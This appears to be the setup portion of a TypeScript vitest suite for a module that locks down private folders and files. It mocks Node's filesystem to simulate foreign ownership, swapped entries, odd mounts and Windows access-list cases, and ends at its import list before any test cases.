/* The folder pin, the one-time pass, the legacy-home tightening, the entry
 * checks and the Windows access list, on a real filesystem under a temp
 * folder. Every case runs the POSIX branch as 'linux' and the Windows branch
 * as 'win32', on any machine, because the platform is a parameter. */
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import { spawnSync } from 'child_process';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';

const diagnostics = vi.hoisted(() => ({ diagnostic: vi.fn() }));
vi.mock('../shared/diagnostics', () => diagnostics);

const execFile = vi.hoisted(() => vi.fn());
/* Answers as execFile's fake does, at once: the fakes call back synchronously. */
const execFileSync = vi.hoisted(() => vi.fn());
vi.mock('child_process', async (importOriginal) => ({
  ...(await importOriginal<typeof import('child_process')>()),
  execFile,
  execFileSync,
}));

/* Delegates to the real fs. A test can name an entry whose chmod through a
 * descriptor fails with an errno, the way a locked entry or a failing disk
 * fails it; entries that read as another account's (lstat, stat and the
 * descriptor of an entry opened by its path) or as on another device (the
 * pass's lstat); a filesystem that records no owner, where every descriptor
 * reads as another account's; an entry that is replaced, or removed, between
 * the pass's lstat and its open, the way the sidecar's temp-and-rename writes
 * replace one; the Linux hard-link setting (null where there is none, as on macOS);
 * and renames that fail, the way a Windows lock fails them. Each listing
 * records the mode its folder had then. An openSync whose
 * flags carry libuv's UV_FS_O_EXLOCK (0x10000000 on Windows) opens without
 * it, and holds the file as Windows' share mode 0 does: until its descriptor
 * closes, a rename or removal of that path fails with EBUSY. A folder can be
 * named to sit on a network share: realpathSync.native then reports the UNC
 * path Windows reports for it. A folder can be named to list as a Windows
 * reparse point, with the real path Windows reports for it. */
const control = vi.hoisted(() => ({
  failChmodFor: null as { entry: string; code: string } | null,
  changedDirectoryIdentity: null as string | null,
  refusedDirectoryFlags: null as number | null,
  refuseContainer: false,
  ownedByAnotherAccount: new Set<string>(),
  /* Links whose target, as stat follows them, or a descriptor opened through
   * them, reads as another account's. */
  targetOfAnotherAccount: new Set<string>(),
  /* Links that read as another account's to lstat alone: the link, not its target. */
  linkOfAnotherAccount: new Set<string>(),
  ownershipNotRecorded: false,
  onAnotherDevice: new Set<string>(),
  lstatCalls: [] as string[],
  replaceBeforeOpen: null as { entry: string; by: 'file' | { linkTo: string } | 'nothing' } | null,
  protectedHardlinks: null as string | null,
  forbidWholeFileRead: null as string | null,
  /* What each read of /proc/self/mountinfo gives, or what gives it at each
   * read, as a table that lists a mount made since an earlier read; null to
   * read the real one. */
  mountInfo: null as string | Buffer | (() => string) | null,
  /* The errno each read of /proc/self/mountinfo fails with, or null to read it. */
  mountInfoFails: null as string | null,
  /* The errnos the next reads of /proc/self/mountinfo fail with, one each,
   * first, or null for a read among them that works. */
  mountInfoFailures: [] as (string | null)[],
  /* How many times /proc/self/mountinfo was read, at once or not. */
  mountInfoReads: 0,
  /* What each read of /proc/self/fdinfo/<fd> gives: its text, as a kernel
   * with no mount IDs writes it, or the errno the read fails with; null to
   * read the real file. */
  fdInfo: null as string | { code: string } | null,
  renameFailCode: null as string | null,
  renameFailTimes: 0,
  /* How many renames go through before `renameFailTimes` starts to fail them. */
  renameFailSkip: 0,
  /* The removal of a path that ends so fails with EPERM, as Windows refuses one. */
  rmFailSuffix: null as string | null,
  lastWriteOpts: undefined as unknown,
  failPartialWrite: false,
  refuseUnlink: false,
  mountBoundary: '',
  /* A folder chmod the filesystem ignores, or refuses with this errno. */
  folderChmod: null as 'ignore' | string | null,
  /* False for a macOS volume that resolves no file IDs, as FAT and exFAT. */
  volumeIdsResolve: true,
  /* Folders whose open is denied, as a macOS access-list deny entry denies it. */
  openDenied: new Set<string>(),
  /* The errno an open of `openDenied` fails with: EPERM where macOS's privacy
   * protection or a file flag denies it. */
  openDeniedCode: 'EACCES',
  /* Folders whose listing fails with this errno, by the path it was asked
   * for or, for a folder listed through its open descriptor, its own path. */
  readdirFails: new Map<string, string>(),
  /* Folders whose synchronous listing with types fails with this errno at
   * the lstat of one entry, by the path it was asked for, as Node's does on
   * a filesystem that gives no entry types, as NFSv3, XFS without ftype or
   * 9p, for an entry removed since the listing or one whose name holds a
   * byte no valid UTF-8 holds. */
  readdirEntryFails: new Map<string, string>(),
  /* The mode each folder had when the pass listed it, by its path. */
  modesWhenListed: new Map<string, number>(),
  /* A filesystem that keeps no modes, such as exFAT on macOS, which reports
   * group and other bits on every entry, a new 0600 file included. */
  widenModes: false,
  /* Entries lstat and lstatSync can't reach though their folder lists them,
   * as Node can't reach a name with a lone UTF-16 surrogate on Windows, or a
   * junction that leads by a volume name to a folder that isn't there. */
  lstatMissing: new Set<string>(),
  /* Entries whose lstat fails with this errno, as Windows denies one. */
  lstatFails: new Map<string, string>(),
  /* An open that follows a link whatever its flags, as Node's does on Windows,
   * which has no O_NOFOLLOW. */
  openFollowsLinks: false,
  /* The flags of each openSync that asked for share mode 0, by its path. */
  exclusiveOpens: [] as { entry: string; flags: number }[],
  /* Folders on a network share, by path, with the UNC path Windows reports as their real path. */
  networkShares: new Map<string, string>(),
  /* Entries their folder lists as reparse points, as libuv lists every Windows
   * reparse point as a link while its lstat follows a junction that leads to
   * a volume name, by path, with the real path fs.promises.realpath reports for
   * each, or null where Windows reports none. */
  reparsePoints: new Map<string, string | null>(),
  /* Folders whose chmod through a descriptor reports success and keeps the old mode. */
  chmodIgnoredFor: new Set<string>(),
  /* Entries whose move by fs.promises.rename fails with this errno, by the
   * path the pass knows them by, as Linux refuses to give a folder the user
   * can't write a new parent (EACCES). */
  renameFails: new Map<string, string>(),
  /* Entries that read as root's to lstat, to lstatSync, statSync and the
   * pass's lstat, and to a descriptor opened on them, as a Docker bind mount
   * or a sudo run leaves them. */
  ownedByRoot: new Set<string>(),
  /* /etc/nsswitch.conf, or null where there is none, as on macOS, or the
   * errno each read of it fails with. */
  nsswitch: null as string | { code: string } | null,
  /* Runs before and after each openSync, by the path it opens, as another
   * account swaps an entry between a check and an open. */
  onOpenSync: null as ((entry: string, phase: 'before' | 'after') => void) | null,
  /* Entries whose accessSync is denied, as a macOS access-list deny entry
   * denies it though the mode bits allow it. */
  accessSyncDenied: new Set<string>(),
  /* Entries whose accessSync fails with this errno, as a flaky network share
   * fails one (EIO). */
  accessSyncFails: new Map<string, string>(),
  /* Runs once before the next copyFileSync, by the path it copies, as another
   * account swaps a name between a check and a copy. */
  beforeCopyFile: null as ((source: string) => void) | null,
  /* Entries at or below which every synchronous lookup (mkdirSync, lstatSync,
   * statSync, realpathSync, existsSync, openSync, readlinkSync, readdirSync,
   * rmSync, unlinkSync) fails with EIO, as another account's FUSE daemon can
   * fail one at its mount's top or below it; existsSync answers false, as it
   * does for any error. A lookup that reaches one through a link counts too,
   * as through a link another account planted in the home that leads there. */
  syncLookupsFail: new Set<string>(),
  /* Each synchronous lookup at or below a `syncLookupsFail` entry, or that
   * reaches one through a link, as `<call> <path the lookup was given>`. */
  syncLookups: [] as string[],
  /* The path of each readlinkSync, in order. */
  readlinks: [] as string[],
  /* The path of each readdirSync, in order. */
  readdirs: [] as string[],
  /* Entries whose readlinkSync fails with this errno, as a security module
   * denies one (EPERM), or the user's own FUSE mount whose program is gone
   * fails one (ENOTCONN). */
  readlinkFails: new Map<string, string>(),
  /* Folders a lookup finds by another spelling of their path too, by that
   * spelling, with the path they were made at, as a filesystem that ignores
   * case finds `SHARE` by `share` and lists it by the one name. lstatSync,
   * readlinkSync and readdirSync follow it. */
  respelled: new Map<string, string>(),
  /* The path of each lstatSync, in order. */
  lstatSyncCalls: [] as string[],
  /* The names a synchronous listing of a folder as bytes gives, by its path,
   * in place of what the folder holds, as a CIFS share mounted with nocase
   * over a server that keeps case lists both `THEIRMOUNT` and `theirmount`,
   * which a disk that ignores case can't hold here. */
  listedNames: new Map<string, string[]>(),
}));
vi.mock('fs', async (importOriginal) => {
  const actual = await importOriginal<typeof import('fs')>();
  const directoryPaths = new Map<string, string>();
  const descriptorPaths = new Map<number, string>();
  const logicalPath = (entry: string) =>
    path.join(directoryPaths.get(path.dirname(entry)) ?? path.dirname(entry), path.basename(entry));
  const foreign = <S extends fs.Stats | fs.BigIntStats>(seen: S, logical: string | undefined): S => {
    if (control.ownedByRoot.has(logical ?? '')) {
      if (typeof seen.uid === 'bigint') (seen as fs.BigIntStats).uid = 0n;
      else (seen as fs.Stats).uid = 0;
      return seen;
    }
    if (!control.ownedByAnotherAccount.has(logical ?? '')) return seen;
    if (typeof seen.uid === 'bigint') (seen as fs.BigIntStats).uid += 1n;
    else (seen as fs.Stats).uid += 1;
    return seen;
  };
  const open = async (...args: Parameters<typeof actual.promises.open>) => {
    const logical = logicalPath(String(args[0]));
    const replace = control.replaceBeforeOpen;
    if (replace !== null && logical === replace.entry) {
      control.replaceBeforeOpen = null;
      // No rename puts a file or a link over a folder, so a folder goes first.
      if (actual.lstatSync(replace.entry, { throwIfNoEntry: false })?.isDirectory()) actual.rmSync(replace.entry, { recursive: true });
      const replacement = `${replace.entry}.replacement`;
      if (replace.by === 'file') {
        actual.writeFileSync(replacement, 'replaced');
        actual.chmodSync(replacement, 0o644);
      } else if (replace.by !== 'nothing') {
        actual.symlinkSync(replace.by.linkTo, replacement);
      }
      if (replace.by !== 'nothing') actual.renameSync(replacement, replace.entry);
    }
    if (control.openDenied.has(logical)) {
      throw Object.assign(new Error(`${control.openDeniedCode}: permission denied, open '${logical}'`), { code: control.openDeniedCode });
    }
    const [file, flags, mode] = args;
    const followed = control.openFollowsLinks && typeof flags === 'number' ? flags & ~actual.constants.O_NOFOLLOW : flags;
    const handle = await actual.promises.open(file, followed, mode);
    const stat = await handle.stat({ bigint: true });
    if (stat.isDirectory() && control.volumeIdsResolve) {
      const anchor = process.platform === 'darwin' ? `/.vol/${stat.dev}/${stat.ino}` : `/proc/self/fd/${handle.fd}`;
      directoryPaths.set(anchor, logical);
    }
    const failure = control.failChmodFor;
    if (failure !== null && logical === failure.entry) {
      handle.chmod = async () => {
        throw Object.assign(new Error(`${failure.code}: forced by test, fchmod`), { code: failure.code });
      };
    }
    if (control.chmodIgnoredFor.has(logical)) handle.chmod = async () => undefined;
    if (control.changedDirectoryIdentity === logical) {
      const original = handle.stat.bind(handle);
      handle.stat = (async () => {
        const reported = await original({ bigint: true });
        reported.ino += 1n;
        return reported;
      }) as typeof handle.stat;
    }
    // The opened entry reads as the pass's lstat read it, so only the pass's own guards keep it out.
    if (control.ownedByAnotherAccount.has(logical) || control.onAnotherDevice.has(logical) || control.ownedByRoot.has(logical)) {
      const original = handle.stat.bind(handle);
      handle.stat = (async () => {
        const reported = await original({ bigint: true });
        if (control.ownedByAnotherAccount.has(logical)) reported.uid += 1n;
        if (control.ownedByRoot.has(logical)) reported.uid = 0n;
        if (control.onAnotherDevice.has(logical)) reported.dev += 1n;
        return reported;
      }) as typeof handle.stat;
    }
    if (control.widenModes) {
      const original = handle.stat.bind(handle);
      handle.stat = (async (opts?: fs.StatOptions) => widened((await original(opts as fs.StatOptions & { bigint?: false })) as fs.Stats)) as typeof handle.stat;
    }
    return handle;
  };
  const widened = <S extends fs.Stats | fs.BigIntStats>(seen: S): S => {
    if (!control.widenModes) return seen;
    if (typeof seen.mode === 'bigint') (seen as fs.BigIntStats).mode |= 0o077n;
    else (seen as fs.Stats).mode |= 0o077;
    return seen;
  };
  const lstat = async (entry: string, options?: { bigint?: boolean }) => {
    const logical = logicalPath(entry);
    control.lstatCalls.push(logical);
    if (control.lstatMissing.has(logical)) throw Object.assign(new Error(`ENOENT: no such file or directory, lstat '${logical}'`), { code: 'ENOENT' });
    const failure = control.lstatFails.get(logical);
    if (failure !== undefined) throw Object.assign(new Error(`${failure}: forced by test, lstat '${logical}'`), { code: failure });
    if (!options?.bigint) return widened(await actual.promises.lstat(entry));
    const seen = await actual.promises.lstat(entry, { bigint: true });
    if (control.ownedByAnotherAccount.has(logical) || control.linkOfAnotherAccount.has(logical)) seen.uid += 1n;
    if (control.ownedByRoot.has(logical)) seen.uid = 0n;
    if (control.onAnotherDevice.has(logical)) seen.dev += 1n;
    return widened(seen);
  };
  /* As statSync reads: a link whose target reads as another account's. A
   * link reached through its open folder reads by what it leads to, one link
   * deep: as another account's or root's where that is. */
  const stat = (async (...args: Parameters<typeof actual.promises.stat>) => {
    const seen = await actual.promises.stat(...args);
    const entry = String(args[0]);
    const logical = logicalPath(entry);
    let target = logical;
    try {
      target = path.resolve(path.dirname(logical), await actual.promises.readlink(entry));
    } catch {
      /* Not a link: it reads as itself. */
    }
    if (control.targetOfAnotherAccount.has(entry) || control.ownedByAnotherAccount.has(entry) || control.ownedByAnotherAccount.has(target)) {
      if (typeof seen.uid === 'bigint') (seen as fs.BigIntStats).uid += 1n;
      else (seen as fs.Stats).uid += 1;
    } else if (control.ownedByRoot.has(target)) {
      if (typeof seen.uid === 'bigint') (seen as fs.BigIntStats).uid = 0n;
      else (seen as fs.Stats).uid = 0;
    }
    return seen;
  }) as typeof actual.promises.stat;
  /* What a read of /proc/self/mountinfo gives, at once or not: the table the
   * test names, as its bytes, or as text where the read asks for an
   * encoding, or null to read the real one. */
  const mountInfo = (encoding: unknown): Buffer | string | null => {
    control.mountInfoReads += 1;
    const failure = control.mountInfoFailures.length > 0 ? control.mountInfoFailures.shift()! : control.mountInfoFails;
    if (failure !== null) throw Object.assign(new Error(`${failure}: forced by test, open '/proc/self/mountinfo'`), { code: failure });
    const table = typeof control.mountInfo === 'function' ? control.mountInfo() : control.mountInfo;
    if (table === null) return null;
    const bytes = Buffer.isBuffer(table) ? table : Buffer.from(table);
    return encoding === undefined || encoding === null ? bytes : bytes.toString('utf8');
  };
  const readFile = async (...args: Parameters<typeof actual.promises.readFile>) => {
    if (String(args[0]) === '/proc/self/mountinfo') {
      const table = mountInfo(args[1]);
      if (table !== null) return table;
    }
    if (String(args[0]).startsWith('/proc/self/fdinfo/') && control.fdInfo !== null) {
      if (typeof control.fdInfo === 'string') return control.fdInfo;
      throw Object.assign(new Error(`${control.fdInfo.code}: forced by test, open '${String(args[0])}'`), { code: control.fdInfo.code });
    }
    if (String(args[0]) === '/etc/nsswitch.conf') {
      if (control.nsswitch === null) throw Object.assign(new Error('ENOENT: no such file'), { code: 'ENOENT' });
      if (typeof control.nsswitch !== 'string') throw Object.assign(new Error(`${control.nsswitch.code}: forced by test, open '/etc/nsswitch.conf'`), { code: control.nsswitch.code });
      return control.nsswitch;
    }
    if (String(args[0]) !== '/proc/sys/fs/protected_hardlinks') return actual.promises.readFile(...args);
    if (control.protectedHardlinks === null) throw Object.assign(new Error('ENOENT: no such file'), { code: 'ENOENT' });
    return control.protectedHardlinks;
  };
  const writeFileSync = (...args: Parameters<typeof actual.writeFileSync>) => {
    if (control.failPartialWrite && typeof args[0] === 'number') {
      actual.writeSync(args[0], 'partial');
      throw Object.assign(new Error('disk full'), { code: 'ENOSPC' });
    }
    if (typeof args[0] !== 'number') control.lastWriteOpts = args[2];
    return actual.writeFileSync(...args);
  };
  /* `entry` with a `respelled` spelling of a folder on its path put back as
   * that folder was made. */
  const respell = (entry: fs.PathLike): fs.PathLike => {
    const text = String(entry);
    for (const [spelled, made] of control.respelled) {
      if (text === spelled || text.startsWith(spelled + path.sep)) return made + text.slice(spelled.length);
    }
    return entry;
  };
  /* Whether the path `entry` is a `syncLookupsFail` entry or sits below one. */
  const atOrBelowFailing = (entry: string) =>
    [...control.syncLookupsFail].some((failing) => entry === failing || entry.startsWith(failing + path.sep));
  /* Where a lookup of `entry` goes: through each link on the way, and through
   * one at its last name too when `followLast`, as every lookup but lstat,
   * readlink, rm, unlink and an open with O_NOFOLLOW follows one. Null where
   * no folder above it is there. */
  const reachedThrough = (entry: string, followLast: boolean): string | null => {
    let at = followLast ? entry : path.dirname(entry);
    const rest = followLast ? [] : [path.basename(entry)];
    for (;;) {
      try {
        return path.join(actual.realpathSync(at), ...rest);
      } catch {
        const above = path.dirname(at);
        if (above === at) return null;
        rest.unshift(path.basename(at));
        at = above;
      }
    }
  };
  /* Whether a lookup of `entry` reaches a `syncLookupsFail` entry, by its own
   * path or through a link on the way (`reachedThrough`). */
  const failsSyncLookups = (entry: fs.PathLike, followLast = true) => {
    if (control.syncLookupsFail.size === 0) return false;
    if (atOrBelowFailing(String(entry))) return true;
    const reached = reachedThrough(path.resolve(String(entry)), followLast);
    return reached !== null && atOrBelowFailing(reached);
  };
  /* Fails a synchronous lookup that reaches a `syncLookupsFail` entry, and records it. */
  const failSyncLookup = (call: string, entry: fs.PathLike | number, followLast = true) => {
    if (typeof entry === 'number' || !failsSyncLookups(entry, followLast)) return;
    control.syncLookups.push(`${call} ${String(entry)}`);
    throw Object.assign(new Error(`EIO: i/o error, ${call} '${String(entry)}'`), { code: 'EIO' });
  };
  const mkdirSync = ((...args: Parameters<typeof actual.mkdirSync>) => {
    failSyncLookup('mkdir', args[0]);
    return actual.mkdirSync(...args);
  }) as typeof actual.mkdirSync;
  const existsSync = (entry: fs.PathLike) => {
    if (failsSyncLookups(entry)) {
      control.syncLookups.push(`exists ${String(entry)}`);
      return false;
    }
    return actual.existsSync(entry);
  };
  const readlinkSync = ((...args: Parameters<typeof actual.readlinkSync>) => {
    failSyncLookup('readlink', args[0], false);
    control.readlinks.push(String(args[0]));
    const failure = control.readlinkFails.get(String(args[0]));
    if (failure !== undefined) throw Object.assign(new Error(`${failure}: forced by test, readlink '${String(args[0])}'`), { code: failure });
    args[0] = respell(args[0]);
    return actual.readlinkSync(...args);
  }) as typeof actual.readlinkSync;
  const EXLOCK = 0x10000000;
  const heldPaths = new Map<number, string>();
  const refuseHeld = (...entries: fs.PathLike[]) => {
    const held = entries.map(String).find((entry) => [...heldPaths.values()].includes(entry));
    if (held !== undefined) throw Object.assign(new Error(`EBUSY: resource busy or locked, '${held}'`), { code: 'EBUSY' });
  };
  const rmSync = (...args: Parameters<typeof actual.rmSync>) => {
    failSyncLookup('rm', args[0], false);
    refuseHeld(args[0]);
    if (control.rmFailSuffix !== null && String(args[0]).endsWith(control.rmFailSuffix)) {
      throw Object.assign(new Error(`EPERM: forced by test, unlink '${String(args[0])}'`), { code: 'EPERM' });
    }
    return actual.rmSync(...args);
  };
  const closeSync = (fd: number) => {
    heldPaths.delete(fd);
    return actual.closeSync(fd);
  };
  const renameSync = (...args: Parameters<typeof actual.renameSync>) => {
    refuseHeld(args[0], args[1]);
    if (control.renameFailSkip > 0) {
      control.renameFailSkip -= 1;
      return actual.renameSync(...args);
    }
    if (control.renameFailTimes > 0) {
      control.renameFailTimes -= 1;
      throw Object.assign(new Error(`${control.renameFailCode}: forced by test`), { code: control.renameFailCode });
    }
    return actual.renameSync(...args);
  };
  const chmod = async (...args: Parameters<typeof actual.promises.chmod>) => {
    if (!control.volumeIdsResolve && String(args[0]).startsWith('/.vol/')) {
      throw Object.assign(new Error(`ENOENT: no such file or directory, chmod '${String(args[0])}'`), { code: 'ENOENT' });
    }
    return actual.promises.chmod(...args);
  };
  const readdir = (async (...args: Parameters<typeof actual.promises.readdir>) => {
    const listed = String(args[0]);
    const logicalFolder = directoryPaths.get(listed) ?? listed;
    const code = control.readdirFails.get(listed) ?? control.readdirFails.get(logicalFolder);
    if (code !== undefined) throw Object.assign(new Error(`${code}: forced by test, scandir '${listed}'`), { code, syscall: 'scandir', path: listed });
    try {
      control.modesWhenListed.set(logicalFolder, actual.statSync(listed).mode & 0o7777);
    } catch {
      /* A folder that is gone; the listing below says so. */
    }
    const names: unknown[] = await actual.promises.readdir(...args);
    return names.map((name) => {
      if (typeof name === 'string' || !control.reparsePoints.has(path.join(logicalFolder, (name as fs.Dirent).name))) return name;
      const reparsePoint: fs.Dirent = Object.assign(Object.create(Object.getPrototypeOf(name)), name);
      return Object.assign(reparsePoint, { isSymbolicLink: () => true, isDirectory: () => false, isFile: () => false });
    });
  }) as typeof actual.promises.readdir;
  const readdirSync = ((...args: Parameters<typeof actual.readdirSync>) => {
    failSyncLookup('readdir', args[0]);
    control.readdirs.push(String(args[0]));
    const code = control.readdirFails.get(String(args[0]));
    if (code !== undefined) throw Object.assign(new Error(`${code}: forced by test, scandir '${String(args[0])}'`), { code, syscall: 'scandir', path: String(args[0]) });
    const entryCode = control.readdirEntryFails.get(String(args[0]));
    if (entryCode !== undefined && (args[1] as { withFileTypes?: boolean } | undefined)?.withFileTypes) {
      const entry = path.join(String(args[0]), '\ufffd');
      throw Object.assign(new Error(`${entryCode}: forced by test, lstat '${entry}'`), { code: entryCode, syscall: 'lstat', path: entry });
    }
    const names = control.listedNames.get(String(args[0]));
    if (names !== undefined && (args[1] as { encoding?: string } | undefined)?.encoding === 'buffer') return names.map((name) => Buffer.from(name));
    args[0] = respell(args[0]);
    return actual.readdirSync(...args);
  }) as typeof actual.readdirSync;
  const realpath = (async (...args: Parameters<typeof actual.promises.realpath>) => {
    const entry = String(args[0]);
    if (!control.reparsePoints.has(entry)) return actual.promises.realpath(...args);
    const real = control.reparsePoints.get(entry);
    if (real === null || real === undefined) throw Object.assign(new Error(`ENOENT: no such file or directory, realpath '${entry}'`), { code: 'ENOENT' });
    return real;
  }) as typeof actual.promises.realpath;
  const rename = async (...args: Parameters<typeof actual.promises.rename>) => {
    const code = control.renameFails.get(logicalPath(String(args[0])));
    if (code !== undefined) throw Object.assign(new Error(`${code}: forced by test, rename '${String(args[0])}'`), { code });
    return actual.promises.rename(...args);
  };
  const promises = { ...actual.promises, open, lstat, stat, readFile, chmod, readdir, realpath, rename };
  const openSync = (...args: Parameters<typeof actual.openSync>) => {
    if (control.refuseContainer && path.basename(String(args[0])) === 'accounts') {
      control.refusedDirectoryFlags = Number(args[1]);
      throw Object.assign(new Error('Directory lookup refused'), { code: 'ELOOP' });
    }
    const [entry, flags, mode] = args;
    if (flags === 'wx') control.lastWriteOpts = { mode: Number(mode) };
    failSyncLookup('open', entry, !(typeof flags === 'number' && (flags & actual.constants.O_NOFOLLOW) !== 0));
    control.onOpenSync?.(String(entry), 'before');
    const exclusive = typeof flags === 'number' && (flags & EXLOCK) !== 0;
    if (exclusive) control.exclusiveOpens.push({ entry: String(entry), flags });
    const fd = exclusive ? actual.openSync(entry, flags & ~EXLOCK, mode) : actual.openSync(...args);
    descriptorPaths.set(fd, String(entry));
    if (exclusive) heldPaths.set(fd, String(entry));
    control.onOpenSync?.(String(entry), 'after');
    return fd;
  };
  const copyFileSync = ((...args: Parameters<typeof actual.copyFileSync>) => {
    const before = control.beforeCopyFile;
    control.beforeCopyFile = null;
    before?.(String(args[0]));
    return actual.copyFileSync(...args);
  }) as typeof actual.copyFileSync;
  const accessSync = ((entry: fs.PathLike, mode?: number) => {
    if (control.accessSyncDenied.has(String(entry))) throw Object.assign(new Error(`EACCES: forced by test, access '${String(entry)}'`), { code: 'EACCES' });
    const failure = control.accessSyncFails.get(String(entry));
    if (failure !== undefined) throw Object.assign(new Error(`${failure}: forced by test, access '${String(entry)}'`), { code: failure });
    return actual.accessSync(entry, mode);
  }) as typeof actual.accessSync;
  const fstatSync = ((fd: number, options?: fs.StatOptions) => {
    const seen = actual.fstatSync(fd, options as fs.StatOptions & { bigint?: false });
    if (control.ownershipNotRecorded) {
      if (typeof seen.uid === 'bigint') (seen as unknown as fs.BigIntStats).uid += 1n;
      else seen.uid += 1;
      return seen;
    }
    if (control.targetOfAnotherAccount.has(descriptorPaths.get(fd) ?? '')) {
      if (typeof seen.uid === 'bigint') (seen as unknown as fs.BigIntStats).uid += 1n;
      else seen.uid += 1;
      return seen;
    }
    return foreign(seen, descriptorPaths.get(fd));
  }) as typeof actual.fstatSync;
  const lstatSync = ((entry: fs.PathLike, options?: fs.StatSyncOptions) => {
    control.lstatSyncCalls.push(String(entry));
    failSyncLookup('lstat', entry, false);
    if (control.lstatMissing.has(String(entry))) {
      if (options?.throwIfNoEntry === false) return undefined;
      throw Object.assign(new Error(`ENOENT: no such file or directory, lstat '${String(entry)}'`), { code: 'ENOENT' });
    }
    const failure = control.lstatFails.get(String(entry));
    if (failure !== undefined) throw Object.assign(new Error(`${failure}: forced by test, lstat '${String(entry)}'`), { code: failure });
    const seen = actual.lstatSync(respell(entry), options);
    if (seen && control.linkOfAnotherAccount.has(String(entry))) {
      if (typeof seen.uid === 'bigint') (seen as fs.BigIntStats).uid += 1n;
      else (seen as fs.Stats).uid += 1;
    }
    return seen && foreign(seen, String(entry));
  }) as typeof actual.lstatSync;
  const statSync = ((entry: fs.PathLike, options?: fs.StatSyncOptions) => {
    failSyncLookup('stat', entry);
    if (!control.volumeIdsResolve && String(entry).startsWith('/.vol/')) {
      throw Object.assign(new Error(`ENOENT: no such file or directory, stat '${String(entry)}'`), { code: 'ENOENT' });
    }
    const seen = actual.statSync(entry, options);
    if (seen && control.targetOfAnotherAccount.has(String(entry))) {
      if (typeof seen.uid === 'bigint') (seen as fs.BigIntStats).uid += 1n;
      else (seen as fs.Stats).uid += 1;
    }
    return seen && foreign(seen, String(entry));
  }) as typeof actual.statSync;
  /* WSL's /mnt/c, exFAT and SMB keep no modes: some refuse a chmod, others
   * report success and keep the old mode. */
  const fchmodSync = (...args: Parameters<typeof actual.fchmodSync>) => {
    if (control.folderChmod === 'ignore') return;
    if (control.folderChmod !== null) {
      throw Object.assign(new Error(`${control.folderChmod}: forced by test, fchmod`), { code: control.folderChmod });
    }
    return actual.fchmodSync(...args);
  };
  const realpathSync = Object.assign((...args: Parameters<typeof actual.realpathSync>) => {
    failSyncLookup('realpath', args[0]);
    return actual.realpathSync(...args);
  }, {
    native: ((entry: fs.PathLike, options?: fs.EncodingOption) => {
      failSyncLookup('realpath', entry);
      return control.networkShares.get(String(entry)) ?? actual.realpathSync.native(entry, options);
    }) as typeof actual.realpathSync.native,
  }) as typeof actual.realpathSync;
  const readFileSync = ((entry: fs.PathOrFileDescriptor, options?: BufferEncoding) => {
    if (entry === '/proc/self/mountinfo') {
      const table = mountInfo(options);
      if (table !== null) return table;
    }
    if (String(entry).startsWith('/proc/self/fdinfo/')) {
      if (control.mountBoundary) {
        const fd = Number(path.basename(String(entry)));
        const name = path.basename(descriptorPaths.get(fd) ?? '');
        return `mnt_id:\t${name === control.mountBoundary ? 2 : 1}\n`;
      }
      if (typeof control.fdInfo === 'string') return control.fdInfo;
      if (control.fdInfo) throw Object.assign(new Error('fdinfo error'), { code: control.fdInfo.code });
    }
    if (typeof entry === 'number' && control.forbidWholeFileRead &&
        actual.fstatSync(entry).ino === actual.statSync(control.forbidWholeFileRead).ino) {
      throw new Error('unexpected unbounded read of an artifact');
    }
    return options === undefined ? actual.readFileSync(entry) : actual.readFileSync(entry, options);
  }) as typeof actual.readFileSync;
  const unlinkSync = ((...args: Parameters<typeof actual.unlinkSync>) => {
    failSyncLookup('unlink', args[0], false);
    if (control.refuseUnlink) throw Object.assign(new Error('unlink denied'), { code: 'EPERM' });
    return actual.unlinkSync(...args);
  }) as typeof actual.unlinkSync;
  const mocked = { ...actual, promises, readFileSync, openSync, closeSync, fstatSync, lstatSync, statSync, readdirSync, realpathSync, writeFileSync, renameSync, rmSync, unlinkSync, fchmodSync, accessSync, copyFileSync, mkdirSync, existsSync, readlinkSync };
  return { ...mocked, default: mocked };
});

/* os.userInfo throws where the user has no entry in the account database, as
 * in some containers and sandboxes; `noUserEntry` makes it throw so. */
const accountDatabase = vi.hoisted(() => ({ noUserEntry: false }));
vi.mock('os', async (importOriginal) => {
  const actual = await importOriginal<typeof import('os')>();
  const userInfo = ((...args: Parameters<typeof actual.userInfo>) => {
    if (accountDatabase.noUserEntry) throw Object.assign(new Error('ENOENT: no such file or directory, uv_os_get_passwd'), { code: 'ENOENT' });
    return actual.userInfo(...args);
  }) as typeof actual.userInfo;
  const mocked = { ...actual, userInfo };
  return { ...mocked, default: mocked };
});

/* Off Windows toNamespacedPath returns a path as it is. While `asOnWindows`,
 * it adds `\\?\`, as Windows does to an absolute path. */
const namespacedPaths = vi.hoisted(() => ({ asOnWindows: false }));
vi.mock('path', async (importOriginal) => {
  const actual = await importOriginal<typeof import('path')>();
  const toNamespacedPath = (entry: string) => (namespacedPaths.asOnWindows ? `\\\\?\\${entry}` : actual.toNamespacedPath(entry));
  const mocked = { ...actual, toNamespacedPath };
  return { ...mocked, default: mocked };
});

import {
  ChangedWhileChecked,
  checkedHomeFile,
  appendPrivateLog,
  StartRefused,
  HARD_LINKS_CUT_MARKER,
  MOVED_ASIDE_DIR,
  NAMED_ENTRIES_CAP,
  PRIVATE_MODES_MARKER,
  OwnerUnread,
  PrivateFolderError,
  type OncePassResult,
  checkPrivateEntries,
  checkPrivateTreeOnce,
  checkTaskCheckout,
  createPrivateAccountRoot,
  cutForeignHardLinksOnce,
  homePassIsDone,
  isAcceptedOwner,
  othersFuseStartRefusal,
  pinAccountRoots,
  pinPrivateDir,
  provenExposure,
  readOwnFile,
  readLinkOwners,
  readOwnTextFileSync,
  readWindowsOwners,
  refusalOfFileAt,
  refusalOfFolderTree,
  refusalOfHome,
  refusalOfName,
  removeTreeOnParentMount,
  restrictHomeOutsideProfile,
  restrictToOwnerOnWindows,
  ownerOnlySddl,
  startRefusalOfHome,
  sddlIsOwnerOnly,
  setHomeRefusedHook,
  tightenHomeOnce,
  toolEnvironmentRefusal,
  tightenLegacyHome,
  uiCacheIsHeld,
  volumeKeepsAccessLists,
  writeEnvFileAtomic,
  writePrivateFileSync,
} from './private-files';
import { ICACLS, POWERSHELL, WHOAMI, linkOwnerReadAnswer, linkOwnerReadPaths, ownerReadAnswer, ownerReadPaths, powershellScript, restoredEntryList, restoredList, whoamiAnswer, writeSavedList, type FakeOwner, type RestoredEntryList, type RestoredList } from '../../tests/helpers/windowsTools';
import { HOME_PASS_WAIT_LIMIT_MS, holdForHomePass, untilHomePassFinishes } from './home-pass-gate';
import { migrateLegacyHomeInto, pinPrivateHomes, readEnvFileAt } from './cowork-home';
